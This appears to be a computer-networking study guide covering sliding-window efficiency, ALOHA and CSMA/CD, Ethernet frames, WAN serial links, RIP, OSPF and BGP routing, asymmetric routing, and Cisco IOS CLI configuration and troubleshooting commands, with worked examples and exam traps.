Notation: Tt = frame transmission time, Tp = propagation time, **a = Tp / Tt**. Ignore ACK time unless stated. Stop-and-wait cycle time = Tt + 2 x Tp.

| Protocol | Sender window | Receiver window | Sequence numbers needed | Efficiency (no errors) |
| --- | --- | --- | --- | --- |
| Stop-and-wait | 1 | 1 | 2 (1 bit) | 1 / (1 + 2a) |
| Go-Back-N (GBN) | N | 1 | N + 1 minimum (N <= 2^k - 1) | N / (1 + 2a), capped at 1 |
| Selective Repeat (SR) | N | N | 2N minimum (N <= 2^(k-1)) | N / (1 + 2a), capped at 1 |

- **Throughput = efficiency x bandwidth.** **Window for 100% utilisation:** N = 1 + 2a, rounded up.
- **GBN:** cumulative ACKs. On a loss or timeout the sender resends that frame and **all frames after it**. The receiver discards out-of-order frames, so it needs no buffer.
- **SR:** the receiver buffers out-of-order frames and acknowledges each frame individually. Only the lost frame is resent.
- **With frame error probability p** (a = Tp / Tt, window N):

  | Protocol | Efficiency | Expected transmissions per frame |
  | --- | --- | --- |
  | Stop-and-wait | (1 - p) / (1 + 2a) | 1 / (1 - p) |
  | Selective Repeat | N(1 - p) / (1 + 2a), capped at (1 - p) | 1 / (1 - p) |
  | Go-Back-N, N < 1 + 2a | N(1 - p) / ((1 + 2a)(1 - p + Np)) | (1 - p + Np) / (1 - p) |
  | Go-Back-N, N >= 1 + 2a | (1 - p) / (1 + 2ap) | (1 + 2ap) / (1 - p) |

  In GBN each error wastes about N frames (or 1 + 2a, whichever window actually fills the pipe), because the sender goes back and resends everything after the lost frame. *Example:* p = 0.1, a = 3: stop-and-wait = 0.9 / 7 = 12.9%. GBN with N = 7 = 1 + 2a gives 0.9 / (1 + 0.6) = 56.25%. SR with N = 7 gives 0.9 = 90%. **Piggybacking:** the ACK rides inside the next data frame going the other way.

**Worked example.** Frames are 1000 B, link is 1 Mbps, one-way propagation 25 ms. Tt = 8 ms, a = 3.125. Stop-and-wait efficiency = 1 / 7.25 = about 13.8%, throughput about 138 Kbps. Window for 100% = 1 + 2a = 7.25, so 8 frames. GBN needs 9 sequence numbers (**4 bits**). SR needs 16 (**4 bits**). Another: 2 Mbps, 1000-bit frames, one-way delay 10 ms gives a = 20, efficiency 1/41 = 2.4%, window 41, GBN needs 6 bits and SR needs 7 bits.

#### Data Link Exam Traps

- Bit stuffing inserts after five 1s, and the flag has six 1s.
- Parity cannot detect an even number of errors. CRC with a good generator can.
- GBN window must be at most 2^k - 1, SR window at most 2^(k-1). Do not mix them up.
- Convert frame size in bytes and bandwidth in bits per second before computing Tt.

# Medium Access Control (MAC) Protocols

When many stations share one channel, the MAC protocol decides who may transmit. Families: **channel partitioning** (TDMA, FDMA, CDMA), **random access** (ALOHA, CSMA, CSMA/CD, CSMA/CA) and **taking turns** (token ring, polling).

**Pure ALOHA:** send whenever a frame is ready. The **vulnerable time = 2 x Tfr**. With G = average frames generated per frame time, **S = G x e^(-2G)**, maximum **S = 1/(2e) = about 0.184** at G = 0.5. *Example:* on a 1 Mbps channel at G = 0.5 the throughput is about 184 Kbps.

**Slotted ALOHA:** frames start only at slot boundaries. **Vulnerable time = Tfr**. **S = G x e^(-G)**, maximum **S = 1/e = about 0.368** at G = 1.

**CSMA** (listen before sending). Collisions still happen because of propagation delay. **1-persistent:** transmit immediately when idle, and keep sensing when busy. **Non-persistent:** if busy, wait a random time then sense again. **p-persistent (slotted):** when idle, transmit with probability p, else wait one slot.

**CSMA/CD (Ethernet, wired, half-duplex)**

1. Sense the carrier. If idle, transmit.
2. **Keep listening while transmitting.** On a collision, stop and send a **jam signal** (32 to 48 bits).
3. Wait using **binary exponential backoff**: after the n-th collision pick K at random from {0, 1, ..., 2^n - 1} (n capped at 10) and wait K x slot time, where **slot time = 512 bit times** (51.2 microseconds at 10 Mbps). Give up after 16 attempts.
4. After the first collision K is 0 or 1, so two colliding stations collide again with probability 1/2.

**Minimum frame size rule.** The sender must still be transmitting when a collision signal returns from the farthest station, so **Tt >= 2 x Tp**, which gives **L\_min = 2 x Tp x B** (equivalently a <= 0.5). The maximum network length is d = (L x v) / (2 x B). *Example:* B = 10 Mbps and one-way Tp = 25.6 microseconds gives L\_min = 512 bits = 64 bytes. *Example:* a 1 Gbps network 1 km long with v = 2 x 10^8 m/s has Tp = 5 microseconds, so L\_min = 10,000 bits = 1250 bytes. **Efficiency of CSMA/CD** is about 1 / (1 + 6.44a) in many GATE solutions (Tanenbaum's version is 1 / (1 + 2ea) = 1 / (1 + 5.44a)). Use the formula given in the question if there is one.

**CSMA/CA (Wi-Fi, IEEE 802.11):** wireless stations cannot listen while sending, and the **hidden terminal problem** means a sender may not hear a competitor. A station waits for the channel to be idle for **DIFS**, then counts down a random backoff. The receiver replies with an ACK after the shorter gap **SIFS**. Optional **RTS/CTS**: the CTS tells hidden stations to defer (the NAV timer). It avoids collisions rather than detecting them.

**Token ring:** a token circulates and only the holder may send, so there are no collisions. With a = Tp / Tt and N stations, efficiency is about 1 / (1 + a/N) for early token release and 1 / (1 + (N + 1) x a / N) for delayed token release.

#### MAC Exam Traps

- Vulnerable time: pure ALOHA 2 x Tfr, slotted ALOHA 1 x Tfr. Maximum throughput 18.4% vs 36.8%.
- Minimum frame size uses the round-trip propagation time: L\_min = 2 x Tp x B (use one-way Tp, then double it).
- Backoff range after n collisions is 0 to 2^n - 1 slots, not 1 to 2^n.

# Ethernet (IEEE 802.3): Frame Format and Switching Details

**Frame format** (bytes): Preamble 7, SFD 1, Destination MAC 6, Source MAC 6, Type/Length 2, Payload 46 to 1500, FCS 4.

- Preamble is 7 bytes of 10101010 for clock sync. SFD is 10101011 and marks the frame start. Neither counts as part of the frame size.
- **Minimum frame = 64 B** (6 + 6 + 2 + 46 + 4). **Maximum frame = 1518 B** (14 + 1500 + 4). Payload below 46 B is **padded**.
- Type/Length: a value of 1536 or more is an EtherType (0x0800 IP, 0x0806 ARP), and 1500 or less is a length.
- **MAC address detail:** if the least significant bit of the first byte is 1 it is a multicast. **Broadcast = FF:FF:FF:FF:FF:FF.**
- **Efficiency:** with preamble + SFD (8 B), header + FCS (18 B) and a 12 B inter-frame gap, overhead is 38 B per frame. For a 1500 B payload, efficiency = 1500 / 1538 = about 97.5%.

**Physical variants.** 10BASE5 (thick coax, 500 m segments), 10BASE2 (thin coax, 185 m), 10BASE-T (twisted pair, star topology via hub, 100 m), 100BASE-TX (Fast Ethernet), 1000BASE-T (Gigabit). Classic 10 Mbps Ethernet uses **Manchester encoding**, so the baud rate is **twice** the bit rate (20 Mbaud). Fast Ethernet uses 4B/5B. Half-duplex Gigabit Ethernet uses carrier extension to keep a 512 B slot.

**Learning switch (transparent bridge):** (1) **Learn:** record (source MAC, incoming port) with an ageing timer. (2) **Forward:** if the destination is on the same port the frame arrived on, **filter** it, and if it is known on another port send it only there. (3) **Flood:** if the destination is unknown or is a broadcast or multicast, send out all ports except the incoming one. Switch ports in **full-duplex** mode have no collisions, so CSMA/CD and the 64 B minimum are not needed for correctness.

**Ethernet exam traps:** a switch has one collision domain per port but still one broadcast domain. A hub is one collision domain. Minimum payload is 46 B, minimum frame 64 B.

# WAN Fundamentals: DTE, DCE and Serial Links

A **WAN** (Wide Area Network) connects sites across cities or countries using links **leased from a service provider**. WAN technologies operate mainly at **Layer 1 (physical) and Layer 2 (data link)**, with routers adding Layer 3 routing between sites.

#### WAN Terminology

| Term | Meaning |
| --- | --- |
| CPE (Customer Premises Equipment) | Equipment at the customer site: routers, CSU/DSU |
| Demarcation point (demarc) | Where the provider's responsibility ends and the customer's begins |
| Local loop (last mile) | Cable from the customer to the provider's nearest office |
| CO (Central Office) | Provider facility that terminates local loops |
| Toll / provider network | Provider's backbone between COs |
| CSU/DSU | Digital "modem" for leased lines (T1/E1): provides **clocking**, line coding, and loopback tests |
| Modem | Converts digital data to analog signals for telephone lines |

#### DTE and DCE

- **DTE (Data Terminal Equipment)** is the **end device** that originates or receives data: a router, PC, or terminal at the customer side.
- **DCE (Data Circuit-terminating Equipment, also called Data Communications Equipment)** is the device that **provides clocking** and connects the DTE to the transmission link: a **CSU/DSU or modem**. In a lab, one router acts as the DCE.
- The **DCE sets the line speed (clock)**, and the DTE follows it.

```text
[Router = DTE] ──serial cable── [CSU/DSU = DCE] ═══ provider WAN cloud ═══ [CSU/DSU = DCE] ──serial cable── [Router = DTE]
```

**Serial interface standards:** EIA/TIA-232 (RS-232), EIA/TIA-449, V.35, X.21, EIA-530, HSSI. Cisco routers use a smart serial (DB-60) port with the matching cable.

In a **back-to-back lab link** (two routers joined directly with a DTE cable and a DCE cable), the router at the **DCE cable** end must supply the clock:

```text
R1(config)# interface serial 0/0/0
R1(config-if)# ip address 10.0.0.1 255.255.255.252
R1(config-if)# clock rate 64000          ! DCE side only
R1(config-if)# no shutdown

R2(config)# interface serial 0/0/0
R2(config-if)# ip address 10.0.0.2 255.255.255.252
R2(config-if)# no shutdown
```

```text
R1# show controllers serial 0/0/0         ! shows "DCE V.35, clock rate 64000" or "DTE"
R1# show interfaces serial 0/0/0
R1# show ip interface brief
```

> In production, the provider's CSU/DSU supplies the clock, so `clock rate` is **not** configured. Entering it on a DTE interface returns "This command applies only to DCE interfaces".

**DTE and DCE roles in other WAN technologies:** in X.25 and **Frame Relay**, the customer router is the **DTE** and the provider's switch is the **DCE**. **LMI** keepalives are exchanged between them, and each virtual circuit is identified by a **DLCI**.

**Serial encapsulation**

| Encapsulation | Notes |
| --- | --- |
| HDLC | Default on Cisco serial links, Cisco-proprietary |
| PPP | Open standard: PAP/CHAP authentication, multilink, compression (`encapsulation ppp`, `ppp authentication chap`) |
| Frame Relay | Legacy packet-switched WAN |

| Troubleshooting `show interfaces serial` | Meaning |
| --- | --- |
| `administratively down` | Interface is shut: use `no shutdown` |
| `down / down` | Cable unplugged or no signal from the DCE or provider |
| `up / down` | Layer 2 problem: encapsulation mismatch (HDLC vs PPP), missing `clock rate`, or the far end is down |
| `up / up` | Working |

#### Line Speeds

| Line | Rate |
| --- | --- |
| DS0 | 64 kbps (one voice channel) |
| T1 / DS1 | 1.544 Mbps (24 × DS0), North America |
| E1 | 2.048 Mbps (32 channels, 30 usable), Europe/India |
| T3 / DS3 | 44.736 Mbps (28 × T1) |
| E3 | 34.368 Mbps |
| OC-3 | 155.52 Mbps |

#### WAN Connection Types

| Type | Description | Examples |
| --- | --- | --- |
| Dedicated leased line | Permanent point-to-point link, constant bandwidth | T1/E1, HDLC/PPP serial |
| Circuit-switched | Path set up per call | PSTN dial-up, ISDN |
| Packet-switched | Shared provider network, virtual circuits | X.25, Frame Relay, ATM (legacy), **MPLS**, Metro Ethernet |
| Internet-based | Public internet with security added | Broadband (DSL, cable, fibre), **site-to-site IPsec VPN**, **SD-WAN**, 4G/5G |

Modern WAN links are usually handed over as **Ethernet** at the demarc, so a CSU/DSU is no longer visible. The DTE/DCE model remains important for serial links, telecom exams, and Frame Relay/X.25 concepts.

**Exam traps:** the DCE provides clocking. The `clock rate` command goes on the DCE side only. DTE/DCE is a **Layer 1** concept. The DCE end of a back-to-back cable is the **female** connector, and the DTE end is male.

# Routing and Routing Protocols

#### Routing

The process of selecting a path for traffic to travel across networks, performed by routers using a routing table containing destination networks, next-hop addresses, and metrics.

#### Static Routing

Manually configured routes. Simple, predictable, but doesn't adapt to network changes and doesn't scale well.

#### Dynamic Routing

Routers automatically learn and share routes using routing protocols, adapting to topology changes.

#### Interior Gateway Protocols (IGP) - within an autonomous system

- **RIP (Routing Information Protocol)**: Distance-vector, uses hop count (max 15 hops), simple but slow to converge.
- **OSPF (Open Shortest Path First)**: Link-state protocol, uses cost based on bandwidth, fast convergence, widely used in enterprises.
- **EIGRP (Enhanced Interior Gateway Routing Protocol)**: Cisco-proprietary (now partially open), hybrid distance-vector, fast convergence.

#### Exterior Gateway Protocol

- **BGP (Border Gateway Protocol)**: Path-vector protocol used between autonomous systems; the protocol that runs the internet's backbone routing.

#### Routing Metrics

Values used to determine the best path, such as hop count, bandwidth, delay, load, and reliability.

#### Administrative Distance

A value indicating the trustworthiness of a routing source; lower is more preferred (e.g., directly connected = 0, static = 1, OSPF = 110, RIP = 120).

# Distance Vector and Link State Routing In Depth

#### Forwarding vs Routing

**Forwarding** is moving a packet to the next hop using the forwarding table (per packet, fast). **Routing** is building that table (slow, algorithmic). Routing treats the network as a weighted graph, and the goal is least-cost paths. An **Autonomous System (AS)** is a group of networks under one administration. Intra-AS protocols (IGP) are RIP and OSPF. The inter-AS protocol (EGP) is BGP.

#### Distance Vector (DV) Routing

Each router keeps a table of (destination, cost, next hop) and **periodically sends its whole vector to its direct neighbours only**. It is based on the **Bellman-Ford equation**:

**D\_x(y) = min over all neighbours v of \[ c(x, v) + D\_v(y) \]**

Algorithm: (1) initialise with cost 0 to itself, link cost to neighbours, infinity to everyone else; (2) on receiving a neighbour's vector, compute cost via that neighbour = link cost + neighbour's advertised cost, and keep it if smaller; (3) if the vector changed, send it to neighbours, and repeat until no change.

*Worked example.* Links: A-B = 1, B-C = 2, A-C = 7. A's initial vector is B = 1, C = 7. B advertises C = 2. A computes the cost to C via B as 1 + 2 = 3, which is less than 7, so A updates C = 3 via B.

Characteristics: asynchronous, distributed, a router only knows what its neighbours tell it (routing by rumour), and **good news travels fast but bad news travels slowly**.

**Count-to-infinity problem.** Line topology A - B - C with link costs of 1. A reaches C at cost 2 through B. The link B-C fails. B has lost its route to C, but A still advertises C = 2 (via B). B believes it can reach C through A at cost 3. A then hears B's C = 3 and updates to 4, then B to 5, and so on, counting up to infinity.

Fixes:

- **Define a small infinity** (RIP uses 16).
- **Split horizon:** do not advertise a route to the neighbour from which you learned it.
- **Poison reverse:** advertise it back to that neighbour with cost infinity.
- **Triggered updates** and **hold-down timers.**
- Split horizon does **not** fix loops involving three or more routers.

**RIP details:** metric = **hop count**, maximum 15, **16 means unreachable**. Update every **30 s**, route timeout 180 s, garbage collection 120 s. Runs over **UDP port 520**. RIPv2 adds subnet masks (CIDR) and multicast to 224.0.0.9. Suited only to small networks (diameter at most 15 hops).

#### Link State (LS) Routing

Every router learns the **entire topology** and computes shortest paths itself.

1. Discover neighbours (**Hello** packets) and measure link cost.
2. Build a **link state packet (LSP)** containing the router ID, a sequence number, an age, and the list of (neighbour, cost).
3. **Flood** the LSP to all routers. Each router forwards a new LSP out of every interface except the one it arrived on, and discards old copies using the sequence number.
4. Every router now has the same **link-state database**. Each runs **Dijkstra's algorithm** to build a shortest-path tree and from it the forwarding table.
5. A topology change triggers a new LSP. LSPs are also refreshed periodically.

**Dijkstra's algorithm** (non-negative edge costs only): keep a set of finalised nodes. Repeatedly pick the unfinalised node with the smallest tentative distance, finalise it, and relax its neighbours (dist\[v\] = min(dist\[v\], dist\[u\] + c(u, v))). Complexity is O(V^2) with an array and O((V + E) log V) with a heap.

*Worked example.* Edges: A-B = 2, A-C = 5, B-C = 1, B-D = 4, C-D = 2. Source A.

| Step | Finalised | B | C | D |
| --- | --- | --- | --- | --- |
| Start | A (0) | 2 | 5 | infinity |
| 1 | B (2) | 2 | min(5, 2+1) = 3 | 2+4 = 6 |
| 2 | C (3) | 2 | 3 | min(6, 3+2) = 5 |
| 3 | D (5) | 2 | 3 | 5 |

Final costs: B = 2, C = 3, D = 5. The next hop from A is B for all destinations (shortest-path tree edges: A-B, B-C, C-D).

**OSPF details:** runs **directly over IP (protocol 89)**. **Hierarchical:** the AS is divided into areas connected through the **backbone area 0**, which limits flooding and makes it scalable. Uses Hello packets, **DR/BDR** (designated router and backup) on broadcast networks, and multicast addresses 224.0.0.5 and 224.0.0.6. Supports VLSM, authentication, multiple equal-cost paths and cost based on bandwidth (for example 10^8 / bandwidth).

#### DV vs LS

| Feature | Distance vector | Link state |
| --- | --- | --- |
| Knowledge | Only neighbours' vectors | Complete topology |
| What is sent | Whole table, to neighbours | Own link states, to **all** routers (flooding) |
| Algorithm | Bellman-Ford | Dijkstra |
| Convergence | Slow, count-to-infinity | Fast |
| Computation and memory | Light | Heavy (database and Dijkstra) |
| Scalability | Small networks | Larger networks (areas) |
| Protocol | RIP | OSPF |
| Failure effect | Wrong information can propagate widely | A bad router mostly corrupts its own LSP |

#### Convergence

**Convergence** is the state in which all routers (or switches) have a **consistent, up-to-date view** of the topology and agree on the best paths. **Convergence time** is how long that takes after a change, such as a link failure.

Convergence time = **failure detection + propagation of the news + route computation + installing the new route (FIB update)**.

Until the network converges you get **blackholes** (traffic dropped), **routing loops**, and packet loss.

| Protocol or mechanism | Typical convergence behavior |
| --- | --- |
| RIP | Slow: 30 s updates, 180 s timeout, count-to-infinity risk |
| OSPF | Fast: Hello 10 s / Dead 40 s on Ethernet (tunable), then SPF recalculation |
| EIGRP | Fast: pre-computed feasible successors (DUAL) |
| BGP | Slow and deliberate: large tables, update timers (MRAI), policy processing |
| STP | 30 to 50 s (listening 15 + learning 15 + max age 20) |
| RSTP | Typically about a second or a few seconds |
| HSRP / VRRP | Failover after hello/hold timers (HSRP default 3 s / 10 s) |

How to speed convergence:

- **BFD** (Bidirectional Forwarding Detection): sub-second failure detection.
- Tuned Hello/Dead timers, triggered updates, fast reroute and **ECMP** (equal-cost multipath).
- Incremental or partial SPF, and area design (OSPF areas) to limit the flood scope.
- RSTP/PortFast at Layer 2, and redundant links with fast failover.

> **Other meaning:** "network convergence" can also mean carrying voice, video, and data over a single IP network (converged networks).

**Exam trap:** link-state protocols converge faster than distance-vector because every router floods the change and computes paths itself. Distance-vector routers learn it hop by hop from neighbors.

#### BGP Details

**BGP** (Border Gateway Protocol, version 4) is the **path-vector** protocol that exchanges routes **between autonomous systems** and holds the Internet together. Each route carries the full **AS_PATH** (list of ASes), and a router rejects any route that already contains its own AS number, which prevents loops. BGP is **policy-based**: business relationships and rules decide routes, not just the shortest path. It runs over **TCP port 179**, so it relies on TCP for reliability.

| Item | Value |
| --- | --- |
| ASN | 16-bit (1 to 65535) or 32-bit. Private ASNs: 64512 to 65534 (and 4200000000 to 4294967294) |
| eBGP | Between different ASes. Administrative distance 20, default TTL 1 (peers must be directly connected unless `ebgp-multihop`) |
| iBGP | Between routers inside the same AS. Administrative distance 200 |
| Router ID | Unique 32-bit ID, used as a tie-breaker |

#### BGP Neighbor States

```text
Idle → Connect → Active → OpenSent → OpenConfirm → Established
```

| State | Meaning |
| --- | --- |
| Idle | No connection attempt yet, or last attempt failed |
| Connect | TCP handshake in progress |
| Active | **Still trying** to connect (not a healthy state) |
| OpenSent | OPEN message sent, waiting for the peer's |
| OpenConfirm | OPEN received, waiting for KEEPALIVE |
| Established | Session up, routes are exchanged |

**Message types:** OPEN (ASN, hold time, router ID), UPDATE (advertise or withdraw routes), KEEPALIVE, NOTIFICATION (error, closes the session). Common Cisco timers are keepalive 60 s and hold 180 s.

#### Path Attributes

| Attribute | Purpose |
| --- | --- |
| AS_PATH | AS numbers the route crossed (shorter is preferred, used for loop prevention) |
| NEXT_HOP | Where to send the traffic |
| LOCAL_PREF | Preference **inside** an AS for outbound traffic (higher wins) |
| MED | Hint to a neighbor AS about the preferred entry point (lower wins) |
| ORIGIN | How the route entered BGP (IGP < EGP < incomplete) |
| COMMUNITY | Tag used to apply policies (no-export, provider-defined tags) |
| WEIGHT | Cisco-only, local to one router (higher wins) |

**Best path selection (Cisco order):** highest Weight, highest Local Preference, locally originated, shortest AS_PATH, lowest Origin, lowest MED, eBGP over iBGP, lowest IGP metric to the next hop, then lowest router ID. A helpful memory aid: **W**eight, **L**ocal pref, **L**ocally originated, **A**S path, **O**rigin, **M**ED, **N**eighbor type, **I**GP metric.

#### iBGP Rules and Scaling

- A route learned from an **iBGP** peer is **not re-advertised to other iBGP peers**, because the AS_PATH does not change inside an AS and the loop check would not work. Therefore iBGP needs a **full mesh** (n(n−1)/2 sessions), or **route reflectors** or **confederations** to scale.
- A route learned from eBGP keeps the external NEXT_HOP when passed into iBGP. Use `next-hop-self` so internal routers can reach it. iBGP sessions are usually built between loopbacks (`update-source`).

#### Configuration and Verification (Cisco)

```text
R1(config)# router bgp 65001
R1(config-router)# bgp router-id 1.1.1.1
R1(config-router)# neighbor 203.0.113.2 remote-as 65002
R1(config-router)# network 192.0.2.0 mask 255.255.255.0
R1(config-router)# neighbor 203.0.113.2 prefix-list OUT out
```

```text
R1# show ip bgp summary          ! neighbor state, prefixes received
R1# show ip bgp                  ! BGP table with attributes and best path (>)
R1# show ip bgp neighbors 203.0.113.2 advertised-routes
R1# clear ip bgp 203.0.113.2 soft   ! re-apply policy without dropping the session
```

#### BGP versus IGPs (OSPF, EIGRP, RIP)

| Item | BGP | IGPs |
| --- | --- | --- |
| Scope | Between ASes (and large internal designs) | Inside one AS |
| Metric | Attributes and policy | Cost, hop count, bandwidth/delay |
| Scale | Over a million Internet prefixes | Thousands of routes |
| Convergence | Slow, stable | Fast |
| Transport | TCP 179 | Own protocol, IP, or UDP |
| Neighbors | Configured manually | Usually discovered automatically |

#### Where BGP Is Used

- The **Internet**: ISPs and large networks (**customer, provider, and peer** relationships) and multihoming to two ISPs.
- **MPLS L3VPN** carrier backbones, and data-center fabrics (eBGP between leaf and spine).
- **Cloud connectivity**: AWS Direct Connect and VPN, Azure ExpressRoute, Google Cloud Router.
- **Kubernetes** (Calico BGP mode, MetalLB BGP mode, Cilium BGP) to advertise Pod and Service IPs to the network.

#### Security

- **Hijacks and route leaks** happen when an AS announces prefixes it does not own (the 2008 YouTube/Pakistan Telecom incident).
- Defenses: prefix filters and max-prefix limits, **RPKI route origin validation (ROAs)**, MD5 or TCP-AO authentication, **GTSM** (TTL security), and following **MANRS** practices.

#### Routing Exam Traps

- Dijkstra requires non-negative weights. Bellman-Ford handles negative weights (but not negative cycles).
- In DV a router sends its table only to neighbours. In LS a router sends only its **own** neighbour information, but to everyone.
- RIP's infinity is 16 (so a path of 15 hops is the longest valid one).
- When asked for the DV table after one exchange, use the neighbours' **old** vectors, not values updated in the same round.
- OSPF is not carried over UDP or TCP. BGP uses TCP. RIP uses UDP.

# Asymmetric Routing

In **symmetric routing**, packets return along the **same path** they took going out. In **asymmetric routing**, the **forward path and the return path are different** (for example, traffic leaves through ISP A but replies arrive through ISP B).

```text
          ┌──── Router/Firewall 1 ────┐
Client ───┤                           ├─── Server
          └──── Router/Firewall 2 ────┘

Request:  Client → Firewall 1 → Server
Reply:    Server → Firewall 2 → Client      ← different path
```

Asymmetric routing is **normal and common on the Internet** (each network picks its own best exit). It is not a fault by itself. It becomes a **problem** when a device on only one of the paths needs to see both directions.

> Do not confuse it with **asymmetric bandwidth** (ADSL, where download is faster than upload). That concerns speed, not path.

#### Causes

- Multi-homing (two ISPs) with different outbound and inbound policies.
- **Hot-potato routing**: each network hands traffic off at the nearest exit.
- Different link **costs or metrics** in each direction (OSPF cost configured per interface).
- BGP policy attributes (Local Preference for outbound, AS-path prepending or MED for inbound).
- ECMP/load balancing, policy-based routing, redundant firewall or router pairs, and VPN or GRE tunnels.
- Cloud routing tables and transit gateways, and anycast.

#### Problems It Causes

| Device or feature | Effect |
| --- | --- |
| **Stateful firewall** | Sees the SYN but never the SYN-ACK (or the reverse), so it has no session entry and drops the packets ("no matching session", "TCP out of state") |
| **NAT** | Return traffic does not pass the device holding the translation, so it breaks |
| **uRPF (strict mode)** | Drops packets that arrive on an interface different from the best route back to the source |
| IDS/IPS, load balancers, WAN optimizers | See only half of each flow, so detection and statistics are incomplete |
| TCP and VoIP | Different delay per direction confuses RTT estimates and increases jitter |

#### Detecting It

- Run **traceroute from both ends** (or use a looking glass on the remote network) and compare the paths.
- Check routing tables and policies on both sides (`show ip route`, `show ip bgp`).
- Read firewall logs for "no matching session" or "TCP packet out of state" while the server clearly receives the request.
- Capture packets on both interfaces and see whether only one direction appears.
- Windows: `pathping` and `tracert`. Linux: `mtr`, `traceroute`.

#### Solutions

| Approach | How |
| --- | --- |
| Make routing symmetric | Align metrics and routing policy so forward and return take the same path. Use BGP Local Preference (outbound) and AS-path prepending or MED (inbound) |
| State synchronization | Run firewalls as an **HA pair with session sync**, or as a cluster, so either unit knows the session |
| One egress for NAT | NAT only at one device and route return traffic to it |
| Relax strictness | Use **uRPF loose mode** (or feasible mode) instead of strict |
| Policy-based routing | Send return traffic back to the device that holds the session |
| Firewall exceptions | Asymmetric-routing support or stateless/state-bypass rules for specific flows (reduces inspection, use with care) |
| Cloud | Fix route tables and use consistent appliance routing |

**Exam trap:** asymmetric routing does not break plain routers, which forward each packet independently. It breaks **stateful** devices that keep per-connection state.

# Router Terminal and CLI Commands

A router is administered through a **command-line interface (CLI)**. The examples use **Cisco IOS** syntax, the most common in training and enterprise networks.

#### Ways to Access a Router

| Method | Details |
| --- | --- |
| Console port | Direct, **out-of-band** access (works with no network or IP). Rollover cable RJ-45 to DB-9 or USB console. Settings: **9600 baud, 8 data bits, no parity, 1 stop bit, no flow control** |
| AUX port | Legacy out-of-band access through a modem |
| VTY lines (Telnet / SSH) | **In-band** remote access over the network (`line vty 0 4`). Use SSH |
| Web GUI / HTTPS | Browser management |
| SNMP / NETCONF / RESTCONF / APIs | Monitoring and automation |

Terminal emulators: PuTTY, Tera Term, SecureCRT, `minicom`, or `screen /dev/ttyUSB0 9600` on Linux. On Windows, find the COM port in Device Manager.

#### CLI Modes

| Mode | Prompt | Enter with |
| --- | --- | --- |
| User EXEC | `Router>` | Default after login (limited commands) |
| Privileged EXEC | `Router#` | `enable` (full `show`, `copy`, `reload`) |
| Global configuration | `Router(config)#` | `configure terminal` (`conf t`) |
| Interface configuration | `Router(config-if)#` | `interface gigabitEthernet 0/0` |
| Subinterface | `Router(config-subif)#` | `interface g0/0.10` |
| Line configuration | `Router(config-line)#` | `line console 0`, `line vty 0 4` |
| Routing protocol | `Router(config-router)#` | `router ospf 1`, `router bgp 65001` |
| ROMMON | `rommon 1>` | Boot failure or password recovery (break at boot) |

Moving around: `exit` goes back one level, `end` or `Ctrl+Z` returns to privileged EXEC, and `disable` returns to user EXEC.

#### CLI Help and Shortcuts

| Feature | Use |
| --- | --- |
| `?` | Context help (`show ?`, `ip ?`, `s?` lists commands beginning with s) |
| Tab | Complete a command |
| Abbreviation | Any unique prefix works (`sh run`, `conf t`, `int g0/0`) |
| `\|` filters | `show run \| include ospf`, `\| begin interface`, `\| section router bgp`, `\| exclude !` |
| `no` | Negate a command (`no shutdown`, `no ip route ...`) |
| `do` | Run a privileged command from config mode (`do show ip int brief`) |
| `terminal length 0` | Disable `--More--` paging |
| `Ctrl+A / E / C / R` | Start of line / end of line / abort / redisplay |

Error messages: `% Incomplete command` (needs more arguments), `% Invalid input detected at '^' marker` (typo or wrong mode), `% Ambiguous command` (prefix matches several commands).

#### Basic Configuration

```text
Router> enable
Router# configure terminal
Router(config)# hostname R1
R1(config)# no ip domain-lookup                    ! stop DNS lookups on mistyped commands
R1(config)# enable secret <strong-password>        ! hashed privileged password
R1(config)# service password-encryption
R1(config)# banner motd # Authorized access only #
R1(config)# ip domain-name lab.local
R1(config)# username admin secret <password>
R1(config)# crypto key generate rsa modulus 2048
R1(config)# ip ssh version 2
R1(config)# line console 0
R1(config-line)# logging synchronous
R1(config-line)# exec-timeout 10 0
R1(config)# line vty 0 4
R1(config-line)# login local
R1(config-line)# transport input ssh
R1(config)# interface gigabitEthernet 0/0
R1(config-if)# description LAN
R1(config-if)# ip address 192.168.1.1 255.255.255.0
R1(config-if)# no shutdown
R1(config)# ip route 0.0.0.0 0.0.0.0 203.0.113.1    ! default route
R1(config)# end
R1# copy running-config startup-config             ! or: write memory
```

The **running-config** is in RAM and lost on reload. The **startup-config** is in NVRAM and loaded at boot. Always save.

#### Show and Verification Commands

| Command | Shows |
| --- | --- |
| `show running-config` / `show startup-config` | Active / saved configuration |
| `show version` | IOS version, uptime, memory, config register |
| `show ip interface brief` | Every interface, IP, and status/protocol (first command to run) |
| `show interfaces [type number]` | Detailed status, speed/duplex, **counters and errors** |
| `show ip route` | Routing table |
| `show ip protocols` | Running routing protocols and their parameters |
| `show ip ospf neighbor` / `show ip bgp summary` | OSPF adjacencies / BGP sessions |
| `show arp` | ARP table |
| `show mac address-table` (switch) | CAM table |
| `show vlan brief`, `show interfaces trunk` (switch) | VLANs and trunks |
| `show cdp neighbors [detail]` / `show lldp neighbors` | Directly connected devices |
| `show access-lists`, `show ip nat translations` | ACL hit counts, NAT table |
| `show logging`, `show clock`, `show users`, `show processes cpu` | Logs, time, sessions, CPU |
| `ping`, `traceroute` | Reachability and path |

#### Saving, Backup and Recovery

```text
R1# copy running-config tftp:                 ! back up (see TFTP)
R1# copy tftp: flash:                         ! load an IOS image
R1# erase startup-config                      ! factory-reset the saved config
R1# reload                                    ! reboot
```

- The **configuration register** (`0x2102` normal) controls boot behavior. Setting `0x2142` makes the router ignore the saved config, which is the basis of **password recovery** from ROMMON.
- `debug` commands print live events (`debug ip ospf adj`) but can overload the CPU. Always finish with `undebug all`. Use `terminal monitor` to see debug output over Telnet/SSH.

#### Clearing Counters Before Troubleshooting

Interface counters accumulate **since the last boot or the last clear**, so they mix old problems with current ones. A port showing 4,000 CRC errors may have collected them months ago. **Clearing counters creates a clean baseline**, so any error you see afterwards is happening now.

```text
R1# show interfaces gigabitEthernet 0/0     ! record the "before" output (and the time)
R1# clear counters gigabitEthernet 0/0      ! or: clear counters (all interfaces)
Clear "show interface" counters on this interface [confirm]
... wait 5 to 15 minutes under normal traffic ...
R1# show interfaces gigabitEthernet 0/0     ! do the numbers increase now?
```

The line **"Last clearing of 'show interface' counters ..."** in `show interfaces` tells you how old the counters are.

| Counter | Usual meaning |
| --- | --- |
| CRC / input errors | Bad cable, connector, noise, or duplex mismatch |
| Runts / giants | Collisions or duplex mismatch / oversized frames (MTU mismatch) |
| Collisions / late collisions | Duplex mismatch or cable too long (half-duplex) |
| Output drops | Congestion on the egress queue |
